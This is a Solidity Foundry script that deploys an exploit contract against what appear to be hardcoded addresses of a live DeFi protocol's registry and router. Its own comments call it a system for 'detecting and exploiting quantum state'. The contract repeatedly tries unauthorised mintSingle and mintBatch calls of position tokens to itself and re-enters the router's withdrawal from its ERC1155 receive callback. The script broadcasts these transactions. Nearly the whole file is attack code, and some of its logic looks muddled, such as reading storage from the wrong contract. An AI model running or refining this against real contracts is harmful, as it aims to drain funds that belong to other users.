// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperPositions {
    function mintSingle(
        address srcSender_,
        address dstSender_,
        uint256 superformId_,
        uint256 amount_
    ) external;
    
    function mintBatch(
        address srcSender_,
        address dstSender_,
        uint256[] memory ids_,
        uint256[] memory amounts_
    ) external;
    
    function balanceOf(address account, uint256 id) external view returns (uint256);
    function balanceOfBatch(address[] memory accounts, uint256[] memory ids) external view returns (uint256[] memory);
    function totalSupply(uint256 id) external view returns (uint256);
}

interface IRouter {
    function singleDirectMultiVaultWithdraw(bytes memory data) external payable;
}

interface IERC1155Receiver {
    function onERC1155Received(
        address operator,
        address from,
        uint256 id,
        uint256 value,
        bytes calldata data
    ) external returns (bytes4);
    
    function onERC1155BatchReceived(
        address operator,
        address from,
        uint256[] memory ids,
        uint256[] memory values,
        bytes calldata data
    ) external returns (bytes4);
}

/**
 * @title RobustQuantumStateVault
 * @notice Robust system for detecting and exploiting quantum state
 * 
 * Features:
 * - Multiple observation methods
 * - State checkpointing at every step
 * - Reentrancy depth tracking
 * - Callback implementation
 * - Detailed state analysis
 */
contract RobustQuantumStateVault is IERC1155Receiver {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant ROUTER = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public superPositions;
    address public owner;
    IRouter public router;
    
    // State tracking
    struct StateCheckpoint {
        uint256 timestamp;
        uint256 blockNumber;
        uint256 balance;
        uint256 storageValue;
        uint256 totalSupply;
        bool mintAttempted;
        bool mintSucceeded;
        uint256 reentrancyDepth;
        string context;
    }
    
    StateCheckpoint[] public checkpoints;
    uint256 public reentrancyDepth = 0;
    uint256 public maxDepth = 0;
    
    // Quantum state detection
    bool public quantumStateDetected = false;
    uint256 public quantumBalance = 0;
    uint256 public quantumStorage = 0;
    uint256 public quantumTotalSupply = 0;
    string public quantumContext = "";
    
    // Reentrancy tracking
    mapping(uint256 => bool) public reenteredAtDepth;
    uint256 public totalReentrancyCalls = 0;
    
    // Callback tracking
    bool public callbackTriggered = false;
    uint256 public callbackBalance = 0;
    uint256 public callbackTimestamp = 0;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
        router = IRouter(ROUTER);
    }
    
    /**
     * @notice ERC1155 single token callback
     */
    function onERC1155Received(
        address operator,
        address from,
        uint256 id,
        uint256 value,
        bytes calldata data
    ) external override returns (bytes4) {
        callbackTriggered = true;
        callbackTimestamp = block.timestamp;
        
        console.log("=== ERC1155 Callback ===");
        console.log("Operator:", operator);
        console.log("ID:", id);
        console.log("Value:", value);
        
        // Create checkpoint during callback
        StateCheckpoint memory cp = createCheckpoint("CALLBACK");
        cp.mintAttempted = true;
        cp.mintSucceeded = true; // If we're in callback, mint succeeded
        
        // Read quantum state during callback
        callbackBalance = ISuperPositions(msg.sender).balanceOf(address(this), id);
        cp.balance = callbackBalance;
        cp.storageValue = readStorageDirect(address(this), id);
        cp.totalSupply = ISuperPositions(msg.sender).totalSupply(id);
        
        checkpoints.push(cp);
        
        console.log("Balance in callback:");
        console.log(callbackBalance);
        console.log("Storage value:");
        console.log(cp.storageValue);
        console.log("Total supply:");
        console.log(cp.totalSupply);
        
        // Detect quantum state
        if (callbackBalance > 0 || cp.storageValue > 0) {
            quantumStateDetected = true;
            quantumBalance = callbackBalance;
            quantumStorage = cp.storageValue;
            quantumTotalSupply = cp.totalSupply;
            quantumContext = "CALLBACK";
            
            console.log("QUANTUM STATE DETECTED IN CALLBACK!");
        }
        
        // Reenter if we have quantum state and haven't reentered at this depth
        if (quantumStateDetected && !reenteredAtDepth[reentrancyDepth]) {
            console.log("Reentering from callback...");
            reenteredAtDepth[reentrancyDepth] = true;
            totalReentrancyCalls++;
            this.reenterWithdrawal(value);
        }
        
        return this.onERC1155Received.selector;
    }
    
    /**
     * @notice ERC1155 batch callback
     */
    function onERC1155BatchReceived(
        address operator,
        address from,
        uint256[] memory ids,
        uint256[] memory values,
        bytes calldata data
    ) external override returns (bytes4) {
        callbackTriggered = true;
        callbackTimestamp = block.timestamp;
        
        console.log("=== ERC1155 Batch Callback ===");
        
        StateCheckpoint memory cp = createCheckpoint("BATCH_CALLBACK");
        cp.mintAttempted = true;
        cp.mintSucceeded = true;
        
        if (ids.length > 0) {
            callbackBalance = ISuperPositions(msg.sender).balanceOf(address(this), ids[0]);
            cp.balance = callbackBalance;
            cp.storageValue = readStorageDirect(address(this), ids[0]);
        }
        
        checkpoints.push(cp);
        
        if (callbackBalance > 0) {
            quantumStateDetected = true;
            quantumBalance = callbackBalance;
            quantumContext = "BATCH_CALLBACK";
        }
        
        return this.onERC1155BatchReceived.selector;
    }
    
    /**
     * @notice Called by router during withdrawal
     */
    function withdraw(uint256 amount) external returns (uint256) {
        reentrancyDepth++;
        if (reentrancyDepth > maxDepth) {
            maxDepth = reentrancyDepth;
        }
        
        console.log("=== Withdraw Called ===");
        console.log("Depth:", reentrancyDepth);
        console.log("Amount:", amount);
        
        // Checkpoint before mint
        StateCheckpoint memory before = createCheckpoint("BEFORE_MINT");
        checkpoints.push(before);
        
        // Attempt mint to this contract (triggers callback)
        bool mintSuccess = false;
        try ISuperPositions(superPositions).mintSingle(
            address(this),
            address(this),
            SUPERFORM_ID,
            amount
        ) {
            mintSuccess = true;
            console.log("Mint succeeded");
        } catch (bytes memory reason) {
            console.log("Mint failed");
            console.logBytes(reason);
        }
        
        // Checkpoint after mint attempt
        StateCheckpoint memory afterMint = createCheckpoint("AFTER_MINT");
        afterMint.mintAttempted = true;
        afterMint.mintSucceeded = mintSuccess;
        
        // Read state after mint attempt
        afterMint.balance = ISuperPositions(superPositions).balanceOf(address(this), SUPERFORM_ID);
        afterMint.storageValue = readStorageDirect(address(this), SUPERFORM_ID);
        afterMint.totalSupply = ISuperPositions(superPositions).totalSupply(SUPERFORM_ID);
        
        checkpoints.push(afterMint);
        
        console.log("Balance after mint:");
        console.log(afterMint.balance);
        console.log("Storage after mint:");
        console.log(afterMint.storageValue);
        
        // Detect quantum state
        if (afterMint.balance > before.balance || afterMint.storageValue > before.storageValue) {
            quantumStateDetected = true;
            quantumBalance = afterMint.balance;
            quantumStorage = afterMint.storageValue;
            quantumTotalSupply = afterMint.totalSupply;
            quantumContext = "AFTER_MINT";
            
            console.log("QUANTUM STATE DETECTED AFTER MINT!");
        }
        
        // Also try batch mint
        if (!mintSuccess) {
            console.log("Attempting batch mint...");
            try this.attemptBatchMint(amount) {
                console.log("Batch mint succeeded");
            } catch {
                console.log("Batch mint failed");
            }
        }
        
        reentrancyDepth--;
        
        return amount;
    }
    
    /**
     * @notice Attempt batch mint
     */
    function attemptBatchMint(uint256 amount) external {
        uint256[] memory ids = new uint256[](1);
        uint256[] memory amounts = new uint256[](1);
        ids[0] = SUPERFORM_ID;
        amounts[0] = amount;
        
        ISuperPositions(superPositions).mintBatch(
            address(this),
            address(this),
            ids,
            amounts
        );
    }
    
    /**
     * @notice Reenter withdrawal
     */
    function reenterWithdrawal(uint256 amount) external {
        console.log("=== Reentering Withdrawal ===");
        console.log("Current depth:", reentrancyDepth);
        
        // Checkpoint before reentry
        StateCheckpoint memory beforeReentry = createCheckpoint("BEFORE_REENTRY");
        checkpoints.push(beforeReentry);
        
        bytes memory data = "";
        try router.singleDirectMultiVaultWithdraw(data) {
            console.log("Reentrant withdrawal succeeded");
        } catch (bytes memory reason) {
            console.log("Reentrant withdrawal failed");
            console.logBytes(reason);
        }
        
        // Checkpoint after reentry
        StateCheckpoint memory afterReentry = createCheckpoint("AFTER_REENTRY");
        afterReentry.balance = ISuperPositions(superPositions).balanceOf(address(this), SUPERFORM_ID);
        checkpoints.push(afterReentry);
    }
    
    /**
     * @notice Create state checkpoint
     */
    function createCheckpoint(string memory context) internal view returns (StateCheckpoint memory) {
        StateCheckpoint memory cp;
        cp.timestamp = block.timestamp;
        cp.blockNumber = block.number;
        cp.reentrancyDepth = reentrancyDepth;
        cp.context = context;
        cp.balance = ISuperPositions(superPositions).balanceOf(address(this), SUPERFORM_ID);
        cp.storageValue = readStorageDirect(address(this), SUPERFORM_ID);
        cp.totalSupply = ISuperPositions(superPositions).totalSupply(SUPERFORM_ID);
        return cp;
    }
    
    /**
     * @notice Read storage directly
     */
    function readStorageDirect(address account, uint256 id) internal view returns (uint256) {
        bytes32 slot = keccak256(abi.encode(account, id));
        uint256 value;
        assembly {
            value := sload(slot)
        }
        return value;
    }
    
    /**
     * @notice Get all checkpoints
     */
    function getAllCheckpoints() external view returns (StateCheckpoint[] memory) {
        return checkpoints;
    }
    
    /**
     * @notice Get checkpoint count
     */
    function getCheckpointCount() external view returns (uint256) {
        return checkpoints.length;
    }
    
    /**
     * @notice Analyze state transitions
     */
    function analyzeStateTransitions() external view {
        console.log("=== State Transition Analysis ===");
        console.log("Total checkpoints:", checkpoints.length);
        console.log("Max depth:", maxDepth);
        console.log("Quantum state detected:", quantumStateDetected ? 1 : 0);
        
        for (uint256 i = 0; i < checkpoints.length; i++) {
            StateCheckpoint memory cp = checkpoints[i];
            console.log("\nCheckpoint", i, ":");
            console.log("  Context:", cp.context);
            console.log("  Depth:", cp.reentrancyDepth);
            console.log("  Balance:", cp.balance);
            console.log("  Storage:", cp.storageValue);
            console.log("  Total Supply:", cp.totalSupply);
            console.log("  Mint attempted:", cp.mintAttempted ? 1 : 0);
            console.log("  Mint succeeded:", cp.mintSucceeded ? 1 : 0);
        }
    }
    
    receive() external payable {}
}

/**
 * @title TestRobustQuantumStateSystem
 * @notice Test the robust quantum state system
 */
contract TestRobustQuantumStateSystem is Script {
    function run() external {
        console.log("=== Robust Quantum State System Test ===");
        
        vm.startBroadcast();
        
        RobustQuantumStateVault vault = new RobustQuantumStateVault();
        console.log("Vault deployed:");
        console.log(address(vault));
        console.log("SuperPositions:");
        console.log(vault.superPositions());
        
        console.log("\n=== Testing Scenarios ===");
        
        // Scenario 1: Direct mint to contract
        console.log("\n--- Scenario 1: Direct Mint to Contract ---");
        try ISuperPositions(vault.superPositions()).mintSingle(
            address(vault),
            address(vault),
            6277101736751488202320413448177351359564071351542378021769,
            1 ether
        ) {
            console.log("Mint succeeded");
        } catch {
            console.log("Mint failed");
        }
        
        // Scenario 2: Batch mint
        console.log("\n--- Scenario 2: Batch Mint ---");
        uint256[] memory ids = new uint256[](1);
        uint256[] memory amounts = new uint256[](1);
        ids[0] = 6277101736751488202320413448177351359564071351542378021769;
        amounts[0] = 1 ether;
        
        try ISuperPositions(vault.superPositions()).mintBatch(
            address(vault),
            address(vault),
            ids,
            amounts
        ) {
            console.log("Batch mint succeeded");
        } catch {
            console.log("Batch mint failed");
        }
        
        // Scenario 3: Withdraw call (simulated)
        console.log("\n--- Scenario 3: Withdraw Call ---");
        vault.withdraw(1 ether);
        
        // Analyze results
        console.log("\n=== Analysis ===");
        vault.analyzeStateTransitions();
        
        console.log("\n=== Summary ===");
        console.log("Checkpoints:", vault.getCheckpointCount());
        console.log("Max depth:", vault.maxDepth());
        console.log("Quantum detected:", vault.quantumStateDetected() ? 1 : 0);
        console.log("Callback triggered:", vault.callbackTriggered() ? 1 : 0);
        console.log("Total reentrancy calls:", vault.totalReentrancyCalls());
        
        if (vault.quantumStateDetected()) {
            console.log("\nQUANTUM STATE FOUND:");
            console.log("Balance:", vault.quantumBalance());
            console.log("Storage:", vault.quantumStorage());
            console.log("Context:", vault.quantumContext());
        }
        
        vm.stopBroadcast();
    }
}






